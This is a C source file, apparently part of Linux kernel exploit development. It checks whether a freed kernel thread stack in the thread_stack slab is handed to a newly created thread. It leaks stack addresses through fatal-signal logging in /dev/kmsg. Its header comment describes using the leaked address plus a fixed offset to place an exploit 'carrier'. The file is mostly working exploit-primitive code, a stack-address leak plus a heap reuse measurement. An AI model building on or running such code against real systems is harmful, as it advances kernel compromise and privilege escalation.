/* Does a new thread reuse the kernel stack of a just-dead sibling?
 *
 * CONFIG_VMAP_STACK is off, so kernel stacks come from the `thread_stack`
 * slab cache (order-2, 16 KiB).  When a process dies its stack object is freed
 * back to that cache; the next clone() may get the very same object.
 *
 * If reliable, this closes the loop without needing to read the kernel log:
 *   1. fork a child that faults -> kernel logs its task.stack (print-fatal-signals)
 *   2. child dies, its stack returns to thread_stack
 *   3. parent pthread_create()s a new thread
 *   4. that thread's kernel stack may well be the SAME object
 *   5. the thread can then use A = leaked_stack + 0x3870 for the carrier
 *
 * This tool measures step 4 by leaking the new thread's stack too (via a second
 * fault) and comparing.  Runs as root because it needs /dev/kmsg to read leaks.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/wait.h>
#include <unistd.h>

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    int eg = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(1000); timeout_ms--; continue; } break; }
        eg = 0;
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

/* fork a child that faults; return the stack the kernel reported for it */
static uint64_t fault_and_leak(void)
{
    pid_t c = fork();
    if (c == 0) {
        volatile int *p = (volatile int *)0x12345000;
        *p = 1;
        _exit(0);
    }
    uint64_t leak = 0;
    for (int i = 0; i < 200 && !leak; i++) {
        leak = read_stack_leak(100);
        if (!leak) usleep(20000);
    }
    int st;
    waitpid(c, &st, 0);
    return leak;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int fd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (fd >= 0) { write(fd, "1\n", 2); close(fd); }
    else { printf("[sr] cannot enable print-fatal-signals\n"); return 1; }
    printf("[sr] uid=%d\n", getuid());

    int rounds = 8, same = 0;
    uint64_t prev = 0;
    for (int r = 0; r < rounds; r++) {
        uint64_t s = fault_and_leak();
        if (!s) { printf("[sr] round %d: no leak\n", r); continue; }
        printf("[sr] round %d: stack=%#llx", r, (unsigned long long)s);
        if (prev) {
            printf("  delta=%+#llx %s", (long long)(s - prev),
                   s == prev ? "<-- SAME OBJECT" : "");
            if (s == prev) same++;
        }
        printf("\n");
        fflush(stdout);
        prev = s;
    }
    printf("[sr] identical-stack rounds: %d/%d\n", same, rounds - 1);
    return 0;
}
